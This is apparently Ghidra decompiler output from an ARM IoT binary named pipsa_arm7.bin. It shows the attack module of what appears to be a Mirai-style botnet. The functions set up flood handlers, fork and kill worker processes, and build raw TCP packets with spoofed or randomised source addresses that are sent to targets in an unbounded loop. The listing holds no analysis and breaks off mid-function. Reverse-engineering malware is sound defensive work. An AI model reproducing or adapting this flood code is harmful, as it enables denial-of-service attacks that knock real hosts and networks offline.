/*
 * Decompilato con Ghidra 11.4.3
 * Programma: pipsa_arm7.bin
 * Architettura: ARM:LE:32:v8
 * Filtro funzioni: .*
 */

// Selezione automatica: 42 di 410 funzioni (stringhe di rete/processi/persistenza/attacco e `main`).

// ---- attack_stop_signal @ 00008244 ----

void attack_stop_signal(void)

{
  *DAT_00008254 = 1;
  return;
}

// ---- attack_get_opt_int @ 00008258 ----

int attack_get_opt_int(int param_1,undefined4 *param_2,uint param_3,int param_4)

{
  undefined4 *puVar1;
  byte *pbVar2;
  uint uVar3;
  int iVar4;
  
  if (param_1 != 0) {
    if (*(byte *)(param_2 + 1) != param_3) {
      iVar4 = 0;
      puVar1 = param_2 + 2;
      do {
        param_2 = puVar1;
        iVar4 = iVar4 + 1;
        if (param_1 == iVar4) {
          return param_4;
        }
        puVar1 = param_2 + 2;
      } while (param_3 != *(byte *)(param_2 + 1));
    }
    pbVar2 = (byte *)*param_2;
    if (pbVar2 != (byte *)0x0) {
      uVar3 = (uint)*pbVar2;
      if (uVar3 - 0x30 < 10) {
        param_4 = 0;
        do {
          param_4 = param_4 * 10 + uVar3;
          pbVar2 = pbVar2 + 1;
          uVar3 = (uint)*pbVar2;
          param_4 = param_4 + -0x30;
        } while (uVar3 - 0x30 < 10);
      }
      else {
        param_4 = 0;
      }
    }
  }
  return param_4;
}

// ---- attack_stop_all @ 0000833c ----

void attack_stop_all(void)

{
  int iVar1;
  int iVar2;
  int iVar3;
  
  iVar1 = DAT_000083a8;
  iVar3 = 0;
  do {
    while( true ) {
      iVar2 = DAT_000083a8;
      if (*(__pid_t *)(iVar3 + iVar1) == 0) break;
      kill(*(__pid_t *)(iVar3 + iVar1),10);
      kill(-*(int *)(iVar3 + iVar2),10);
      *(undefined4 *)(iVar3 + iVar2) = 0;
      iVar3 = iVar3 + 4;
      if (iVar3 == 4000) goto LAB_00008394;
    }
    iVar3 = iVar3 + 4;
  } while (iVar3 != 4000);
LAB_00008394:
  *DAT_000083ac = 0;
  return;
}

// ---- attack_kill_all_and_wait @ 00008490 ----

void attack_kill_all_and_wait(void)

{
  __pid_t _Var1;
  int iVar2;
  int *piVar3;
  int iVar4;
  int iVar5;
  int iVar6;
  int iVar7;
  __pid_t _Var8;
  __pid_t *p_Var9;
  __pid_t local_1f60 [2000];
  
  iVar6 = DAT_00008600;
  iVar7 = 0;
  iVar5 = 0;
  do {
    iVar4 = *(int *)(iVar5 + iVar6);
    if (iVar4 != 0) {
      local_1f60[iVar7] = iVar4;
    }
    *(undefined4 *)(iVar5 + DAT_00008600) = 0;
    iVar5 = iVar5 + 4;
    if (iVar4 != 0) {
      iVar7 = iVar7 + 1;
    }
  } while (iVar5 != 4000);
  if (0 < iVar7) {
    iVar6 = 0;
    do {
      while( true ) {
        _Var8 = local_1f60[iVar6];
        iVar5 = getppid_of(_Var8);
        _Var1 = getpid();
        iVar6 = iVar6 + 1;
        if (iVar5 != _Var1) break;
        kill(_Var8,9);
        if (iVar6 == iVar7) goto LAB_0000852c;
      }
    } while (iVar6 != iVar7);
  }
LAB_0000852c:
  iVar4 = 0;
  iVar6 = 0;
  iVar5 = 0;
LAB_00008538:
  do {
    if (iVar7 <= iVar6) {
      do {
        if (iVar4 == 0) {
          return;
        }
        iVar5 = iVar5 + 1;
        usleep(20000);
        if (0x95 < iVar5) {
          return;
        }
        iVar4 = 0;
        iVar6 = 0;
      } while (-1 < -iVar7);
    }
    p_Var9 = local_1f60 + iVar6;
    _Var1 = *p_Var9;
    if (0 < _Var1) {
      iVar2 = getppid_of(_Var1);
      _Var8 = getpid();
      if (iVar2 == _Var8) {
        iVar2 = kill(_Var1,9);
        if ((iVar2 == 0) || (piVar3 = __errno_location(), *piVar3 != 3)) {
          iVar4 = iVar4 + 1;
          iVar6 = iVar6 + 1;
          goto LAB_00008538;
        }
        *p_Var9 = 0;
      }
      else {
        *p_Var9 = 0;
      }
    }
    iVar6 = iVar6 + 1;
  } while( true );
}

// ---- attack_pthread_create @ 00008604 ----

void attack_pthread_create
               (pthread_t *param_1,pthread_attr_t *param_2,__start_routine *param_3,void *param_4)

{
  pthread_create(param_1,param_2,param_3,param_4);
  return;
}

// ---- attack_kill_workers @ 00008668 ----

void attack_kill_workers(void)

{
  *DAT_00008694 = 1;
  kill(0,10);
  return;
}

// ---- attack_get_source @ 00008698 ----

in_addr_t attack_get_source(int param_1,undefined4 *param_2)

{
  undefined4 *puVar1;
  in_addr_t iVar2;
  byte *pbVar3;
  int iVar4;
  uint uVar5;
  undefined4 *puVar6;
  
  if (param_1 != 0) {
    puVar6 = param_2;
    if (*(char *)(param_2 + 1) != '\x1e') {
      iVar4 = 0;
      puVar1 = param_2 + 2;
      do {
        puVar6 = puVar1;
        iVar4 = iVar4 + 1;
        if (iVar4 == param_1) goto LAB_000086e0;
        puVar1 = puVar6 + 2;
      } while (*(char *)(puVar6 + 1) != '\x1e');
    }
    pbVar3 = (byte *)*puVar6;
    if ((pbVar3 != (byte *)0x0) && (uVar5 = (uint)*pbVar3, uVar5 - 0x30 < 10)) {
      iVar4 = 0;
      do {
        iVar4 = iVar4 * 10 + uVar5;
        pbVar3 = pbVar3 + 1;
        uVar5 = (uint)*pbVar3;
        iVar4 = iVar4 + -0x30;
      } while (uVar5 - 0x30 < 10);
      if (iVar4 != 0) {
        if (*(char *)(param_2 + 1) != '\x19') {
          iVar4 = 0;
          puVar6 = param_2 + 2;
          do {
            param_2 = puVar6;
            iVar4 = iVar4 + 1;
            if (iVar4 == param_1) {
              return 0xffffffff;
            }
            puVar6 = param_2 + 2;
          } while (*(char *)(param_2 + 1) != '\x19');
        }
        if ((char *)*param_2 == (char *)0x0) {
          return 0xffffffff;
        }
        iVar2 = inet_addr((char *)*param_2);
        return iVar2;
      }
    }
  }
LAB_000086e0:
  return *DAT_00008790;
}

// ---- attack_parse @ 00008794 ----

undefined4 attack_parse(int param_1,uint param_2,uint *param_3)

{
  int *piVar1;
  byte bVar2;
  int iVar3;
  void *pvVar4;
  void *__ptr;
  uint uVar5;
  uint uVar6;
  int iVar7;
  uint uVar8;
  uint uVar9;
  byte *pbVar10;
  uint uVar11;
  
  uVar9 = 0;
  *param_3 = 0;
  param_3[1] = 0;
  param_3[2] = 0;
  param_3[3] = 0;
  param_3[4] = 0;
  if (3 < param_2) {
    memcpy(param_3,param_1,4);
    uVar5 = *param_3;
    *param_3 = uVar5 >> 0x18 | (uVar5 & 0xff0000) >> 8 | (uVar5 & 0xff00) << 8 | uVar5 << 0x18;
    if ((param_2 != 4) &&
       (*(undefined1 *)(param_3 + 1) = *(undefined1 *)(param_1 + 4), param_2 != 5)) {
      uVar5 = (uint)*(byte *)(param_1 + 5);
      *(byte *)((int)param_3 + 5) = *(byte *)(param_1 + 5);
      if ((uVar5 != 0) && (param_2 = param_2 - 6, uVar5 * 5 <= param_2)) {
        pvVar4 = calloc(uVar5,0x18);
        param_3[2] = (uint)pvVar4;
        if (pvVar4 != (void *)0x0) {
          pbVar10 = (byte *)(param_1 + 6);
          if (*(char *)((int)param_3 + 5) != '\0') {
            iVar7 = 0;
            do {
              memcpy((int)pvVar4 + iVar7 + 0x10,pbVar10,4);
              *(byte *)(param_3[2] + iVar7 + 0x14) = pbVar10[4];
              pvVar4 = (void *)param_3[2];
              *(undefined4 *)((int)pvVar4 + iVar7 + 4) = *(undefined4 *)((int)pvVar4 + iVar7 + 0x10)
              ;
              *(undefined2 *)((int)pvVar4 + iVar7) = 2;
              uVar9 = uVar9 + 1;
              pbVar10 = pbVar10 + 5;
              param_2 = param_2 - 5;
              iVar7 = iVar7 + 0x18;
            } while (uVar9 < *(byte *)((int)param_3 + 5));
          }
          if (param_2 == 0) {
LAB_000089c8:
            free((void *)param_3[2]);
            pvVar4 = (void *)param_3[4];
            param_3[2] = 0;
            uVar9 = param_3[3];
            if (pvVar4 != (void *)0x0) {
              if ((byte)uVar9 != 0) {
                uVar5 = 0;
                do {
                  __ptr = *(void **)((int)pvVar4 + uVar5 * 8);
                  uVar5 = uVar5 + 1;
                  if (__ptr != (void *)0x0) {
                    free(__ptr);
                  }
                } while ((byte)uVar9 != uVar5);
              }
              free(pvVar4);
            }
            param_3[4] = 0;
            return 0xffffffff;
          }
          bVar2 = *pbVar10;
          *(byte *)(param_3 + 3) = bVar2;
          if (bVar2 != 0) {
            pvVar4 = calloc((uint)bVar2,8);
            param_3[4] = (uint)pvVar4;
            if (pvVar4 == (void *)0x0) {
              free((void *)param_3[2]);
              param_3[2] = 0;
              return 0xffffffff;
            }
            if ((char)param_3[3] != '\0') {
              if ((param_2 != 1) && (*(byte *)((int)pvVar4 + 4) = pbVar10[1], param_2 != 2)) {
                uVar9 = (uint)pbVar10[2];
                param_2 = param_2 - 3;
                if (uVar9 <= param_2) {
                  uVar5 = 0;
                  pbVar10 = pbVar10 + 3;
                  uVar11 = uVar5;
                  while( true ) {
                    uVar8 = param_3[4];
                    pvVar4 = calloc(uVar9 + 1,1);
                    uVar6 = param_3[4];
                    *(void **)(uVar5 + uVar8) = pvVar4;
                    piVar1 = (int *)(uVar5 + uVar6);
                    uVar11 = uVar11 + 1;
                    uVar5 = uVar11 * 8;
                    if (*piVar1 == 0) break;
                    memcpy(*piVar1,pbVar10,uVar9);
                    if ((byte)param_3[3] <= uVar11) {
                      return 0;
                    }
                    iVar7 = param_2 - uVar9;
                    if (iVar7 == 0) break;
                    param_2 = iVar7 - 2;
                    *(byte *)(param_3[4] + uVar5 + 4) = pbVar10[uVar9];
                    iVar3 = uVar9 + 2;
                    if ((iVar7 == 1) ||
                       (uVar9 = (uint)pbVar10[uVar9 + 1], pbVar10 = pbVar10 + iVar3, param_2 < uVar9
                       )) break;
                  }
                }
              }
              goto LAB_000089c8;
            }
          }
          return 0;
        }
      }
    }
  }
  return 0xffffffff;
}

// ---- attack_start @ 00008a38 ----

void attack_start(int param_1,uint param_2,undefined4 param_3,undefined4 param_4,undefined1 param_5,
                 undefined4 param_6)

{
  __pid_t *p_Var1;
  int *piVar2;
  int iVar3;
  __pid_t _Var4;
  uint uVar5;
  int iVar6;
  undefined4 *puVar7;
  _union_1051 _Stack_44;
  undefined4 local_40;
  undefined4 local_3c;
  ulong local_38;
  ulong local_34;
  timespec local_30;
  
  iVar3 = fork();
  p_Var1 = DAT_00008c24;
  *DAT_00008c24 = iVar3;
  if (iVar3 == 0) {
    _Var4 = getpid();
    *DAT_00008c2c = _Var4;
    iVar3 = *p_Var1;
  }
  if (iVar3 != -1) {
    if (iVar3 < 1) {
      setpgid(0,0);
      _Stack_44 = DAT_00008c30;
      local_40 = 0;
      local_3c = 0;
      local_38 = 0;
      local_34 = 0;
      sigemptyset((sigset_t *)&local_38);
      local_40 = 0;
      sigaction(10,(sigaction *)&_Stack_44,(sigaction *)0x0);
      _Var4 = fork();
      *DAT_00008c34 = _Var4;
      piVar2 = DAT_00008c38;
      if (_Var4 == -1) {
        exit(0);
      }
      *DAT_00008c38 = 0;
      if (_Var4 != 0) {
        if (*DAT_00008c40 != 0) {
          puVar7 = *(undefined4 **)*DAT_00008c44;
          if (*(byte *)(puVar7 + 1) != param_2) {
            uVar5 = 0;
            do {
              uVar5 = uVar5 + 1;
              if (uVar5 == *DAT_00008c40) goto LAB_00008bf4;
              puVar7 = (undefined4 *)((int *)*DAT_00008c44)[uVar5];
            } while (*(byte *)(puVar7 + 1) != param_2);
          }
          (*(code *)*puVar7)(param_3,param_4,param_5,param_6);
        }
LAB_00008bf4:
        sleep(5);
        exit(0);
      }
      _Var4 = getppid();
      local_30.tv_sec = *DAT_00008c3c;
      local_30.tv_nsec = DAT_00008c3c[1];
      if ((param_1 != 0) && (*piVar2 == 0)) {
        iVar3 = 0;
        do {
          iVar3 = iVar3 + 1;
          nanosleep(&local_30,(timespec *)0x0);
          if (iVar3 == param_1) break;
        } while (*piVar2 == 0);
      }
      kill(-_Var4,9);
      kill(_Var4,9);
      exit(0);
    }
    iVar6 = 0;
    do {
      if (*(int *)(DAT_00008c28 + iVar6 * 4) == 0) {
        *(int *)(DAT_00008c28 + iVar6 * 4) = iVar3;
        return;
      }
      iVar6 = iVar6 + 1;
    } while (iVar6 != 1000);
  }
  return;
}

// ---- attack_init @ 00008c48 ----

undefined4 attack_init(void)

{
  byte bVar1;
  undefined4 *puVar2;
  byte *pbVar3;
  undefined4 *puVar4;
  void *pvVar5;
  int iVar6;
  
  puVar2 = DAT_0000900c;
  *DAT_0000900c = 0;
  iVar6 = 4;
  do {
    *(undefined4 *)(iVar6 + (int)puVar2) = 0;
    iVar6 = iVar6 + 4;
  } while (iVar6 != 4000);
  puVar4 = (undefined4 *)calloc(1,8);
  puVar2 = DAT_00009014;
  pbVar3 = DAT_00009010;
  bVar1 = *DAT_00009010;
  pvVar5 = (void *)*DAT_00009014;
  *puVar4 = DAT_00009018;
  *(undefined1 *)(puVar4 + 1) = 0;
  pvVar5 = realloc(pvVar5,(bVar1 + 1) * 4);
  bVar1 = *pbVar3;
  *(undefined4 **)((int)pvVar5 + (uint)bVar1 * 4) = puVar4;
  *puVar2 = pvVar5;
  *pbVar3 = bVar1 + 1;
  puVar4 = (undefined4 *)calloc(1,8);
  bVar1 = *pbVar3;
  pvVar5 = (void *)*puVar2;
  *puVar4 = DAT_0000901c;
  *(undefined1 *)(puVar4 + 1) = 1;
  pvVar5 = realloc(pvVar5,(bVar1 + 1) * 4);
  bVar1 = *pbVar3;
  *(undefined4 **)((int)pvVar5 + (uint)bVar1 * 4) = puVar4;
  *pbVar3 = bVar1 + 1;
  *puVar2 = pvVar5;
  puVar4 = (undefined4 *)calloc(1,8);
  bVar1 = *pbVar3;
  pvVar5 = (void *)*puVar2;
  *puVar4 = DAT_00009020;
  *(undefined1 *)(puVar4 + 1) = 2;
  pvVar5 = realloc(pvVar5,(bVar1 + 1) * 4);
  bVar1 = *pbVar3;
  *(undefined4 **)((int)pvVar5 + (uint)bVar1 * 4) = puVar4;
  *pbVar3 = bVar1 + 1;
  *puVar2 = pvVar5;
  puVar4 = (undefined4 *)calloc(1,8);
  bVar1 = *pbVar3;
  pvVar5 = (void *)*puVar2;
  *puVar4 = DAT_00009024;
  *(undefined1 *)(puVar4 + 1) = 3;
  pvVar5 = realloc(pvVar5,(bVar1 + 1) * 4);
  bVar1 = *pbVar3;
  *(undefined4 **)((int)pvVar5 + (uint)bVar1 * 4) = puVar4;
  *pbVar3 = bVar1 + 1;
  *puVar2 = pvVar5;
  puVar4 = (undefined4 *)calloc(1,8);
  bVar1 = *pbVar3;
  pvVar5 = (void *)*puVar2;
  *puVar4 = DAT_00009028;
  *(undefined1 *)(puVar4 + 1) = 4;
  pvVar5 = realloc(pvVar5,(bVar1 + 1) * 4);
  bVar1 = *pbVar3;
  *(undefined4 **)((int)pvVar5 + (uint)bVar1 * 4) = puVar4;
  *pbVar3 = bVar1 + 1;
  *puVar2 = pvVar5;
  puVar4 = (undefined4 *)calloc(1,8);
  bVar1 = *pbVar3;
  pvVar5 = (void *)*puVar2;
  *puVar4 = DAT_0000902c;
  *(undefined1 *)(puVar4 + 1) = 5;
  pvVar5 = realloc(pvVar5,(bVar1 + 1) * 4);
  bVar1 = *pbVar3;
  *(undefined4 **)((int)pvVar5 + (uint)bVar1 * 4) = puVar4;
  *pbVar3 = bVar1 + 1;
  *puVar2 = pvVar5;
  puVar4 = (undefined4 *)calloc(1,8);
  bVar1 = *pbVar3;
  pvVar5 = (void *)*puVar2;
  *puVar4 = DAT_00009030;
  *(undefined1 *)(puVar4 + 1) = 6;
  pvVar5 = realloc(pvVar5,(bVar1 + 1) * 4);
  bVar1 = *pbVar3;
  *(undefined4 **)((int)pvVar5 + (uint)bVar1 * 4) = puVar4;
  *pbVar3 = bVar1 + 1;
  *puVar2 = pvVar5;
  puVar4 = (undefined4 *)calloc(1,8);
  bVar1 = *pbVar3;
  pvVar5 = (void *)*puVar2;
  *puVar4 = DAT_00009034;
  *(undefined1 *)(puVar4 + 1) = 7;
  pvVar5 = realloc(pvVar5,(bVar1 + 1) * 4);
  bVar1 = *pbVar3;
  *(undefined4 **)((int)pvVar5 + (uint)bVar1 * 4) = puVar4;
  *pbVar3 = bVar1 + 1;
  *puVar2 = pvVar5;
  puVar4 = (undefined4 *)calloc(1,8);
  bVar1 = *pbVar3;
  pvVar5 = (void *)*puVar2;
  *puVar4 = DAT_00009038;
  *(undefined1 *)(puVar4 + 1) = 9;
  pvVar5 = realloc(pvVar5,(bVar1 + 1) * 4);
  bVar1 = *pbVar3;
  *(undefined4 **)((int)pvVar5 + (uint)bVar1 * 4) = puVar4;
  *puVar2 = pvVar5;
  *pbVar3 = bVar1 + 1;
  puVar4 = (undefined4 *)calloc(1,8);
  bVar1 = *pbVar3;
  pvVar5 = (void *)*puVar2;
  *puVar4 = DAT_0000903c;
  *(undefined1 *)(puVar4 + 1) = 8;
  pvVar5 = realloc(pvVar5,(bVar1 + 1) * 4);
  bVar1 = *pbVar3;
  *(undefined4 **)((int)pvVar5 + (uint)bVar1 * 4) = puVar4;
  *pbVar3 = bVar1 + 1;
  *puVar2 = pvVar5;
  puVar4 = (undefined4 *)calloc(1,8);
  bVar1 = *pbVar3;
  pvVar5 = (void *)*puVar2;
  *puVar4 = DAT_00009040;
  *(undefined1 *)(puVar4 + 1) = 10;
  pvVar5 = realloc(pvVar5,(bVar1 + 1) * 4);
  bVar1 = *pbVar3;
  *(undefined4 **)((int)pvVar5 + (uint)bVar1 * 4) = puVar4;
  *pbVar3 = bVar1 + 1;
  *puVar2 = pvVar5;
  puVar4 = (undefined4 *)calloc(1,8);
  bVar1 = *pbVar3;
  pvVar5 = (void *)*puVar2;
  *puVar4 = DAT_00009044;
  *(undefined1 *)(puVar4 + 1) = 0xc;
  pvVar5 = realloc(pvVar5,(bVar1 + 1) * 4);
  bVar1 = *pbVar3;
  *puVar2 = pvVar5;
  *(undefined4 **)((int)pvVar5 + (uint)bVar1 * 4) = puVar4;
  *pbVar3 = bVar1 + 1;
  return 1;
}

// ---- attack_ovh_unconf @ 00009048 ----

void attack_ovh_unconf(undefined1 param_1,undefined4 param_2,undefined4 param_3,undefined4 param_4)

{
  undefined1 uVar1;
  undefined2 uVar2;
  undefined4 uVar3;
  undefined4 *puVar4;
  int iVar5;
  pthread_t local_30;
  pthread_t local_2c;
  pthread_t local_28;
  pthread_t local_24;
  
  uVar2 = attack_get_opt_int(param_3,param_4,7,0x50);
  uVar1 = attack_get_opt_int(param_3,param_4,4,0xff);
  uVar3 = attack_get_source(param_3,param_4);
  puVar4 = (undefined4 *)calloc(1,0x14);
  local_30 = 0;
  if (puVar4 != (undefined4 *)0x0) {
    *puVar4 = 0xffffffff;
    *(undefined1 *)(puVar4 + 1) = param_1;
    puVar4[2] = param_2;
    *(undefined2 *)(puVar4 + 3) = uVar2;
    *(undefined1 *)((int)puVar4 + 0xe) = uVar1;
    puVar4[4] = uVar3;
    iVar5 = attack_pthread_create(&local_30,0,DAT_000092a4,puVar4);
    if (iVar5 != 0) {
      free(puVar4);
      local_30 = 0;
    }
  }
  puVar4 = (undefined4 *)calloc(1,0x14);
  local_2c = 0;
  if (puVar4 != (undefined4 *)0x0) {
    *puVar4 = 0xffffffff;
    *(undefined1 *)(puVar4 + 1) = param_1;
    puVar4[2] = param_2;
    *(undefined2 *)(puVar4 + 3) = uVar2;
    *(undefined1 *)((int)puVar4 + 0xe) = uVar1;
    puVar4[4] = uVar3;
    iVar5 = attack_pthread_create(&local_2c,0,DAT_000092a4,puVar4);
    if (iVar5 != 0) {
      free(puVar4);
      local_2c = 0;
    }
  }
  puVar4 = (undefined4 *)calloc(1,0x14);
  local_28 = 0;
  if (puVar4 != (undefined4 *)0x0) {
    *puVar4 = 0xffffffff;
    *(undefined1 *)(puVar4 + 1) = param_1;
    puVar4[2] = param_2;
    *(undefined2 *)(puVar4 + 3) = uVar2;
    *(undefined1 *)((int)puVar4 + 0xe) = uVar1;
    puVar4[4] = uVar3;
    iVar5 = attack_pthread_create(&local_28,0,DAT_000092a4,puVar4);
    if (iVar5 != 0) {
      free(puVar4);
      local_28 = 0;
    }
  }
  puVar4 = (undefined4 *)calloc(1,0x14);
  local_24 = 0;
  if (puVar4 != (undefined4 *)0x0) {
    *puVar4 = 0xffffffff;
    *(undefined1 *)(puVar4 + 1) = param_1;
    puVar4[2] = param_2;
    *(undefined2 *)(puVar4 + 3) = uVar2;
    *(undefined1 *)((int)puVar4 + 0xe) = uVar1;
    puVar4[4] = uVar3;
    iVar5 = attack_pthread_create(&local_24,0,DAT_000092a4,puVar4);
    if (iVar5 != 0) {
      free(puVar4);
      local_24 = 0;
    }
  }
  if (local_30 != 0) {
    pthread_join(local_30,(void **)0x0);
  }
  if (local_2c != 0) {
    pthread_join(local_2c,(void **)0x0);
  }
  if (local_28 != 0) {
    pthread_join(local_28,(void **)0x0);
  }
  if (local_24 != 0) {
    pthread_join(local_24,(void **)0x0);
  }
  return;
}

// ---- attack_tcp_sack2 @ 000096a0 ----

void attack_tcp_sack2(size_t param_1,sockaddr *param_2,undefined4 param_3,undefined4 param_4)

{
  int *piVar1;
  byte bVar2;
  byte bVar3;
  char cVar4;
  byte bVar5;
  byte bVar6;
  byte bVar7;
  byte bVar8;
  byte bVar9;
  byte bVar10;
  ushort uVar11;
  ushort uVar12;
  ushort uVar13;
  ushort uVar14;
  undefined2 uVar15;
  uint uVar16;
  uint uVar17;
  int iVar18;
  void *__ptr;
  int __fd;
  int iVar19;
  byte *pbVar20;
  byte *pbVar21;
  uint uVar22;
  undefined4 uVar23;
  uint uVar24;
  void *__buf;
  sockaddr *psVar25;
  size_t sVar26;
  undefined4 local_38;
  undefined4 local_34;
  undefined4 local_30;
  ushort local_2a [3];
  
  bVar2 = attack_get_opt_int(param_3,param_4,2,0);
  uVar11 = attack_get_opt_int(param_3,param_4,3,0xffff);
  bVar3 = attack_get_opt_int(param_3,param_4,4,0x40);
  cVar4 = attack_get_opt_int(param_3,param_4,5,1);
  uVar12 = attack_get_opt_int(param_3,param_4,6,0xffff);
  uVar13 = attack_get_opt_int(param_3,param_4,7,0xffff);
  uVar16 = attack_get_opt_int(param_3,param_4,0x11,0xffff);
  uVar17 = attack_get_opt_int(param_3,param_4,0x12,0);
  bVar5 = attack_get_opt_int(param_3,param_4,0xb,0);
  bVar6 = attack_get_opt_int(param_3,param_4,0xc,0);
  bVar7 = attack_get_opt_int(param_3,param_4,0xd,0);
  bVar8 = attack_get_opt_int(param_3,param_4,0xe,0);
  bVar9 = attack_get_opt_int(param_3,param_4,0xf,1);
  bVar10 = attack_get_opt_int(param_3,param_4,0x10,0);
  iVar18 = attack_get_source(param_3,param_4);
  if ((param_1 != 0) && (__ptr = calloc(param_1,4), __ptr != (void *)0x0)) {
    local_30 = 1;
    __fd = socket(2,3,6);
    if (__fd != -1) {
      iVar19 = setsockopt(__fd,0,3,&local_30,4);
      if (iVar19 == -1) {
        close(__fd);
      }
      else {
        local_38 = 1;
        local_34 = 0;
        setsockopt(__fd,1,0x15,&local_38,8);
        sVar26 = 0;
        psVar25 = param_2;
        do {
          pbVar20 = (byte *)calloc(0x80,1);
          *(byte **)((int)__ptr + sVar26 * 4) = pbVar20;
          if (pbVar20 != (byte *)0x0) {
            *pbVar20 = *pbVar20 & 0x4f | 0x40;
            *pbVar20 = *pbVar20 & 0xf5 | 5;
            pbVar20[1] = bVar2;
            uVar14 = uVar11 >> 8 | uVar11 << 8;
            pbVar20[8] = bVar3;
            *(ushort *)(pbVar20 + 4) = uVar14;
            if (cVar4 != '\0') {
              uVar14 = 0x40;
            }
            uVar23 = *(undefined4 *)(psVar25 + 1);
            pbVar20[9] = 6;
            if (cVar4 != '\0') {
              *(ushort *)(pbVar20 + 6) = uVar14;
            }
            pbVar20[2] = 0;
            pbVar20[3] = 0x3c;
            *(undefined4 *)(pbVar20 + 0x10) = uVar23;
            *(int *)(pbVar20 + 0xc) = iVar18;
            *(ushort *)(pbVar20 + 0x14) = uVar12 >> 8 | uVar12 << 8;
            pbVar20[0x21] = pbVar20[0x21] & 0xdf | (bVar5 & 1) << 5;
            pbVar20[0x21] = pbVar20[0x21] & 0xef | (bVar6 & 1) << 4;
            pbVar20[0x21] = pbVar20[0x21] & 0xf7 | (bVar7 & 1) << 3;
            pbVar20[0x21] = pbVar20[0x21] & 0xfb | (bVar8 & 1) << 2;
            pbVar20[0x21] = pbVar20[0x21] & 0xfd | (bVar9 & 1) << 1;
            pbVar20[0x20] = pbVar20[0x20] & 0xaf | 0xa0;
            *(ushort *)(pbVar20 + 0x16) = uVar13 >> 8 | uVar13 << 8;
            *(uint *)(pbVar20 + 0x18) =
                 uVar16 >> 0x18 | (uVar16 & 0xff0000) >> 8 | (uVar16 & 0xff00) << 8 | uVar16 << 0x18
            ;
            *(uint *)(pbVar20 + 0x1c) =
                 uVar17 >> 0x18 | (uVar17 & 0xff0000) >> 8 | (uVar17 & 0xff00) << 8 | uVar17 << 0x18
            ;
            pbVar20[0x21] = bVar10 & 1 | pbVar20[0x21] & 0xfe;
            iVar19 = rand_next();
            iVar19 = (iVar19 + 9000) * 0x10000;
            *(ushort *)(pbVar20 + 0x22) =
                 (ushort)((uint)iVar19 >> 8) | (ushort)(byte)((uint)iVar19 >> 0x18);
            uVar14 = rand_next();
            local_2a[0] = (uVar14 & 0xf) + 0x563;
            memset(pbVar20 + 0x28,0,0x14);
            local_2a[0] = local_2a[0] >> 8 | local_2a[0] << 8;
            pbVar20[0x28] = 2;
            pbVar20[0x29] = 4;
            memcpy(pbVar20 + 0x2a,local_2a,2);
            pbVar20[0x2e] = 8;
            pbVar20[0x2f] = 10;
            pbVar20[0x2d] = 2;
            pbVar20[0x2c] = 4;
            local_30 = rand_next();
            memcpy(pbVar20 + 0x30,&local_30,4);
            pbVar20[0x37] = 0;
            pbVar20[0x38] = 1;
            pbVar20[0x3a] = 3;
            pbVar20[0x3b] = 6;
            pbVar20[0x34] = 0;
            pbVar20[0x35] = 0;
            pbVar20[0x36] = 0;
            pbVar20[0x39] = 3;
            if ((int)(pbVar20 + (0x3c - (int)(pbVar20 + 0x28))) < 0x14) {
              pbVar21 = pbVar20 + (int)(pbVar20 + (0x3c - (int)(pbVar20 + 0x28)));
              do {
                pbVar21[0x28] = 1;
                pbVar21 = pbVar21 + 1;
              } while (pbVar21 != pbVar20 + 0x14);
            }
          }
          piVar1 = DAT_00009e08;
          sVar26 = sVar26 + 1;
          psVar25 = (sockaddr *)(psVar25[1].sa_data + 6);
        } while (sVar26 != param_1);
        while (*piVar1 == 0) {
          if (param_1 != 0) {
            sVar26 = 0;
            psVar25 = param_2;
            do {
              __buf = *(void **)((int)__ptr + sVar26 * 4);
              if (__buf != (void *)0x0) {
                if ((byte)psVar25[1].sa_data[2] < 0x20) {
                  uVar24._0_2_ = psVar25[1].sa_family;
                  uVar24._2_1_ = psVar25[1].sa_data[0];
                  uVar24._3_1_ = psVar25[1].sa_data[1];
                  uVar22 = rand_next();
                  uVar22 = (uVar24 >> 0x18 | (uVar24 & 0xff0000) >> 8 | (uVar24 & 0xff00) << 8 |
                           uVar24 << 0x18) + (uVar22 >> psVar25[1].sa_data[2]);
                  *(uint *)((int)__buf + 0x10) =
                       uVar22 >> 0x18 | (uVar22 & 0xff0000) >> 8 | (uVar22 & 0xff00) << 8 |
                       uVar22 * 0x1000000;
                }
                if (iVar18 == -1) {
                  do {
                    do {
                      uVar22 = rand_next();
                    } while (0xfffffffd < uVar22 - 1);
                  } while ((uVar22 >> 0x18 == 0) || (uVar22 >> 0x18 == 0xff));
                  *(uint *)((int)__buf + 0xc) = uVar22;
                }
                if (uVar11 == 0xffff) {
                  uVar15 = rand_next();
                  *(undefined2 *)((int)__buf + 4) = uVar15;
                }
                if (uVar12 == 0xffff) {
                  uVar15 = rand_next();
                  *(undefined2 *)((int)__buf + 0x14) = uVar15;
                }
                if (uVar13 == 0xffff) {
                  uVar15 = rand_next();
                  *(undefined2 *)((int)__buf + 0x16) = uVar15;
                }
                if (uVar16 == 0xffff) {
                  uVar23 = rand_next();
                  *(undefined4 *)((int)__buf + 0x18) = uVar23;
                }
                if (uVar17 == 0xffff) {
                  uVar23 = rand_next();
                  *(undefined4 *)((int)__buf + 0x1c) = uVar23;
                }
                if (bVar5 != 0) {
                  uVar15 = rand_next();
                  *(undefined2 *)((int)__buf + 0x26) = uVar15;
                }
                *(undefined2 *)((int)__buf + 10) = 0;
                uVar15 = checksum_generic(__buf,0x14);
                *(undefined2 *)((int)__buf + 10) = uVar15;
                *(undefined2 *)((int)__buf + 0x24) = 0;
                uVar15 = checksum_tcpudp(__buf,(undefined2 *)((int)__buf + 0x14),0x2800,0x28);
                *(undefined2 *)((int)__buf + 0x24) = uVar15;
                *(undefined2 *)psVar25->sa_data = *(undefined2 *)((int)__buf + 0x16);
                sendto(__fd,__buf,0x3c,0x4000,psVar25,0x10);
              }
              sVar26 = sVar26 + 1;
              psVar25 = (sockaddr *)(psVar25[1].sa_data + 6);
            } while (sVar26 != param_1);
          }
        }
        close(__fd);
        if (param_1 != 0) {
          sVar26 = 0;
          do {
            iVar18 = sVar26 * 4;
            sVar26 = sVar26 + 1;
            free(*(void **)((int)__ptr + iVar18));
          } while (sVar26 != param_1);
        }
      }
    }
    free(__ptr);
  }
  return;
}

// ---- attack_socket @ 00009e0c ----

void attack_socket(int param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  bool bVar1;
  uint uVar2;
  void *__s;
  uint *__ptr;
  int iVar3;
  time_t tVar4;
  ssize_t sVar5;
  int *piVar6;
  uint *puVar7;
  uint uVar8;
  int iVar9;
  size_t __n;
  ushort extraout_r12;
  bool bVar10;
  size_t local_cc;
  fd_set local_c8;
  sockaddr local_48;
  timeval local_38;
